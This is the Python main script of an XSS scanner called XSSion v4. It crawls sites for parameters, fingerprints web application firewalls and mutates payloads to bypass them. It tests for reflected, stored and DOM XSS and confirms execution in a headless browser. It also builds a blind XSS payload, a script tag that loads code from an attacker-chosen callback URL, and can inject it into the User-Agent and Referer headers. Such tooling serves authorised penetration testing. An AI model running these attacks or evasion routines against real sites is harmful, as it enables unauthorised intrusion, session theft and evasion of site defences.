#!/usr/bin/env python3
"""XSSion v4 — Advanced XSS Scanner (Reflected / Stored / DOM / Blind) + bypass engine."""

import sys
import argparse
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Lock

from termcolor import colored

from utils import http, waf as wafmod, context as ctxmod, payloads as plmod
from utils import detectors, browser, crawler
from utils.printer import Reporter

VERSION = "4.0"


def banner():
    print(colored(r"""
      __            ___           ___                        ___           ___
     |  |\         /  /\         /  /\           ___        /  /\         /  /\
     |  |:|       /  /::\       /  /::\         /__/\      /  /::\       /  /::|
     |  |:|      /__/:/\:\     /__/:/\:\        \__\:\    /  /:/\:\     /  /:|:|
     |__|:|__   _\_ \:\ \:\   _\_ \:\ \:\       /  /::\  /  /:/  \:\   /  /:/|:|__
 ____/__/::::\ /__/\ \:\ \:\ /__/\ \:\ \:\   __/  /:/\/ /__/:/ \__\:\ /__/:/ |:| /\
 \__\::::/~~~~ \  \:\ \:\_\/ \  \:\ \:\_\/  /__/\/:/~~  \  \:\ /  /:/ \__\/  |:|/:/
    |~~|:|      \  \:\_\:\    \  \:\_\:\    \  \::/      \  \:\  /:/      |  |:/:/
    |  |:|       \  \:\/:/     \  \:\/:/     \  \:\       \  \:\/:/       |__|::/
    |__|:|        \  \::/       \  \::/       \__\/        \  \::/        /__/:/
     \__\|         \__\/         \__\/                      \__\/         \__\/

        XSSion v4 – Advanced XSS Scanner + Bypass Engine
        Made by: @alhamrizvii
""", "red"))


def show_features():
    banner()
    print(colored("\n[ XSSion v4 – Features ]\n", "green"))
    feats = [
        "Concurrent scanning (thread pool) + connection pooling",
        "Probe-first engine (only fires payloads at reflecting params)",
        "Context-aware reflection (html / attribute / script / comment)",
        "Smart context-tailored payload generation",
        "WAF fingerprint (Cloudflare/Akamai/AWS/Imperva/F5/...) + auto-throttle",
        "Bypass mutations: case-swap, comment/slash/newline, viable encodings",
        "Charset/encoding reflection probe (detects what the app decodes)",
        "Reflected XSS detection (escaped-echo false-positive filter)",
        "Stored/persistent XSS (inject here, detect on other pages)",
        "DOM XSS static analysis (source -> sink)",
        "Headless execution confirmation (Playwright) -> [CONFIRMED]",
        "Crawler + parameter discovery (--crawl)",
        "Blind XSS (callback) + header injection",
        "Verbose levels (-v/-vv), text + JSON output",
    ]
    for f in feats:
        print(colored("  ✔ " + f, "cyan"))
    print(colored(f"\nVersion: {VERSION}", "yellow"))
    sys.exit(0)


def build_parser():
    p = argparse.ArgumentParser(usage="xssion -u <url> -p <payloads.txt> [options]")
    p.add_argument("-u", "--url", help="Target URL with parameters")
    p.add_argument("-p", "--payloads", help="Payload file")
    p.add_argument("-t", "--timeout", type=int, default=10, help="Request timeout (s)")
    p.add_argument("-b", "--blind", help="Blind XSS callback URL")
    p.add_argument("--delay", type=float, default=0, help="Delay between requests (s)")
    p.add_argument("--method", choices=["GET", "POST"], default="GET", help="HTTP method")
    p.add_argument("--threads", type=int, default=20, help="Concurrent workers")
    p.add_argument("--headers", action="store_true", help="Inject blind payload into headers")
    p.add_argument("-H", "--header", action="append", default=[],
                   help="Custom header 'Name: Value' (repeatable)")
    p.add_argument("--cookie", help="Cookie header value")
    # advanced detection
    p.add_argument("--dom", action="store_true", help="DOM XSS static analysis")
    p.add_argument("--stored-url", action="append", default=[],
                   help="URL(s) to check for stored payloads (repeatable)")
    p.add_argument("--confirm", action="store_true",
                   help="Confirm execution with headless browser (Playwright)")
    p.add_argument("--headless-timeout", type=int, default=7000,
                   help="Headless navigation timeout (ms)")
    p.add_argument("--crawl", action="store_true", help="Crawl & discover parameters")
    p.add_argument("--depth", type=int, default=2, help="Crawl depth")
    # bypass
    p.add_argument("--no-waf", action="store_true", help="Disable WAF detection/tuning")
    p.add_argument("--no-mutate", action="store_true", help="Disable bypass mutations")
    p.add_argument("--max-variants", type=int, default=6,
                   help="Max bypass variants per payload (0 = unlimited)")
    p.add_argument("--max-payloads", type=int, default=0,
                   help="Cap total payloads per parameter (0 = unlimited)")
    p.add_argument("--no-charset", action="store_true", help="Disable charset probe")
    p.add_argument("--no-smart", action="store_true", help="Disable smart payloads")
    p.add_argument("--no-probe", action="store_true", help="Test every payload (no pre-probe)")
    # output
    p.add_argument("-o", "--output", default="XSSionv4_results.txt", help="Text output file")
    p.add_argument("--json", help="JSON output file")
    p.add_argument("-v", "--verbose", action="count", default=0, help="Verbose (-v/-vv)")
    p.add_argument("--features", action="store_true", help="Show features")
    p.add_argument("--no-banner", action="store_true", help="Hide banner")
    return p


def main():
    args = build_parser().parse_args()
    if args.features:
        show_features()
    if not args.url or not args.payloads:
        banner()
        build_parser().print_help()
        sys.exit(1)
    if not args.no_banner:
        banner()

    rep = Reporter(verbose=args.verbose)

    with open(args.payloads, "r", errors="ignore") as fh:
        base_payloads = [x.strip() for x in fh if x.strip()]

    extra_headers = http.parse_headers(args.header, args.cookie)
    session = http.build_session(args.threads, extra_headers)

    # ---- target discovery ----
    targets = []  # list of (url, params_dict)
    seed_parsed = urllib.parse.urlparse(args.url)
    seed_params = urllib.parse.parse_qs(seed_parsed.query, keep_blank_values=True)
    if seed_params:
        targets.append((args.url, seed_params))

    if args.crawl:
        rep.info("Crawling for parameters (depth %d)..." % args.depth)
        discovered = crawler.crawl(session, args.url, depth=args.depth,
                                   timeout=args.timeout, verbose=args.verbose)
        for u in discovered:
            pr = urllib.parse.urlparse(u)
            ps = urllib.parse.parse_qs(pr.query, keep_blank_values=True)
            if ps and not any(u == t[0] for t in targets):
                targets.append((u, ps))
        rep.good("Discovered %d parameterized URL(s)" % len(targets))

    if not targets:
        rep.bad("No parameters found (URL has none and --crawl found none).")
        sys.exit(1)

    # ---- WAF detection / tuning ----
    threads, delay = args.threads, args.delay
    waf = None
    if not args.no_waf:
        rep.info("Fingerprinting WAF...")
        waf = wafmod.fingerprint(session, targets[0][0], targets[0][1], args.timeout)
        if waf["detected"]:
            rep.warn("WAF detected: %s%s" %
                     (waf["name"], " (blocking)" if waf["blocked"] else ""))
            threads, delay = wafmod.throttle_profile(waf, threads, delay)
            rep.info("Auto-tuned: threads=%d delay=%.1fs" % (threads, delay))
        else:
            rep.good("No WAF fingerprinted")

    # ---- info banner ----
    print(colored("[+] Targets     :", "green"), len(targets))
    print(colored("[+] Base payload:", "green"), len(base_payloads))
    print(colored("[+] Method      :", "green"), args.method)
    print(colored("[+] Threads     :", "green"), threads)
    print(colored("[+] Mutations   :", "green"), "off" if args.no_mutate else "on")
    print(colored("[+] Confirm(hdls):", "green"),
          ("on" if browser.available() else "unavailable")
          if args.confirm else "off")
    print(colored("-" * 64, "red"))

    lock = Lock()
    stats = {"sent": 0}

    # ---- per-target scan ----
    for url, params in targets:
        rep.info("Scanning %s" % url)
        for param in params:
            # charset probe
            charset_info = None
            if not args.no_charset:
                charset_info = ctxmod.charset_probe(session, url, params, param, args.timeout)
                viable = [k for k, ok in charset_info.items() if ok]
                if viable:
                    rep.v(1, "    [charset] viable encodings: %s" % ", ".join(viable), "cyan")

            # reflection probe -> context
            contexts = []
            if not args.no_probe:
                marker = ctxmod.rand_marker()
                r = http.send(session, url, params, param, marker,
                              method=args.method, timeout=args.timeout, delay=delay)
                if r is not None and marker in (getattr(r, "text", "") or ""):
                    contexts = ctxmod.reflection_context(marker, r.text)
                    rep.good("Param '%s' reflects (context=%s)" %
                             (param, ",".join(contexts) or "?"))
                else:
                    rep.v(1, "    [no-reflect] %s" % param, "cyan")
                    if not args.no_smart:
                        contexts = []  # still try smart payloads below
                    else:
                        continue

            # build payload set (file ∪ smart) then mutate for bypass
            smart_ctx = contexts if not args.no_smart else []
            pset, dropped = plmod.expand(base_payloads, smart_ctx, waf=waf,
                                         charset_info=charset_info,
                                         mutate_on=not args.no_mutate,
                                         max_variants=args.max_variants,
                                         max_total=args.max_payloads)

            rep.v(1, "    [payloads] %d for param '%s'" % (len(pset), param), "cyan")
            if dropped:
                rep.warn("capped payloads for '%s': %d dropped (--max-payloads=%d)"
                         % (param, dropped, args.max_payloads))

            def scan_job(pl, _param=param, _url=url, _params=params):
                r = http.send(session, _url, _params, _param, pl,
                              method=args.method, timeout=args.timeout, delay=delay)
                with lock:
                    stats["sent"] += 1
                if r is None:
                    return None
                # WAF auto-backoff on block status
                if getattr(r, "status_code", 200) in (403, 429, 406):
                    return None
                hit, ctx = detectors.reflected(pl, getattr(r, "text", "") or "")
                if hit:
                    tgt = http.target_url(_url, _params, _param, pl)
                    return {"param": _param, "payload": pl,
                            "context": ",".join(ctx) or "html", "url": tgt}
                return None

            with ThreadPoolExecutor(max_workers=threads) as ex:
                futures = [ex.submit(scan_job, pl) for pl in pset]
                for fut in as_completed(futures):
                    res = fut.result()
                    if res:
                        with lock:
                            rep.add("REFLECTED", res["param"], res["payload"],
                                    res["url"], detail="context=" + res["context"])

    # ---- stored XSS ----
    if args.stored_url:
        rep.info("Checking for stored XSS across %d URL(s)..." % len(args.stored_url))
        for url, params in targets:
            for param in params:
                hits = detectors.stored(session, url, params, param,
                                        args.stored_url, method=args.method,
                                        timeout=args.timeout)
                for h in hits:
                    rep.add("STORED", param, h["payload"], h["found_at"],
                            detail="marker=%s injected via %s" % (h["marker"], url))

    # ---- DOM static analysis ----
    if args.dom:
        rep.info("Running DOM XSS static analysis...")
        for url, params in targets:
            try:
                r = session.get(url, timeout=args.timeout, verify=False)
                dom = detectors.dom_static(getattr(r, "text", "") or "")
            except Exception:
                continue
            if dom["vulnerable"]:
                rep.add("DOM", next(iter(params), "-"), "(static analysis)", url,
                        detail="sources=%s sinks=%s" % (dom["sources"], dom["sinks"]))
            elif dom["sinks"]:
                rep.v(1, "    [dom] sinks but no source @ %s: %s" % (url, dom["sinks"]), "cyan")

    # ---- headless execution confirmation ----
    if args.confirm:
        if not browser.available():
            rep.warn("Headless confirm unavailable — %s" % browser.INSTALL_HINT)
        else:
            rep.info("Confirming execution with headless browser...")
            candidates = [f for f in list(rep.findings)
                          if f["type"] in ("REFLECTED", "DOM")]
            for f in candidates:
                res = browser.confirm(f["url"], timeout_ms=args.headless_timeout,
                                      headers=extra_headers)
                if res.get("executed"):
                    rep.add("CONFIRMED", f["param"], f["payload"], f["url"],
                            detail="signals=%s" % res["signals"])
                elif res.get("error"):
                    rep.v(1, "    [confirm] %s -> %s" % (f["url"], res["error"]), "cyan")

    # ---- blind XSS ----
    if args.blind:
        rep.info("Sending blind XSS payloads...")
        blind_payload = f'"><script src={args.blind}></script>'
        hdrs = {"User-Agent": blind_payload, "Referer": blind_payload} if args.headers else None
        for url, params in targets:
            for param in params:
                http.send(session, url, params, param, blind_payload,
                          method=args.method, timeout=args.timeout, extra_headers=hdrs)
            rep.add("BLIND", "-", blind_payload, url, detail="callback=" + args.blind)

    # ---- output ----
    if rep.findings:
        rep.write_text(args.output)
        if args.json:
            rep.write_json(args.json)

    # ---- summary ----
    counts = rep.counts()
    print(colored("-" * 64, "red"))
    print(colored("[✓] Scan completed", "green"))
    print(colored("[✓] Requests    :", "green"), stats["sent"])
    if waf and waf.get("detected"):
        print(colored("[✓] WAF         :", "green"), waf["name"])
    for kind in ("CONFIRMED", "STORED", "REFLECTED", "DOM", "BLIND"):
        if counts.get(kind):
            print(colored("[✓] %-11s:" % kind, "green"), counts[kind])
    if rep.findings:
        print(colored("[✓] Results     :", "green"),
              args.output + (f" , {args.json}" if args.json else ""))
    else:
        print(colored("[i] No findings.", "yellow"))


if __name__ == "__main__":
    main()
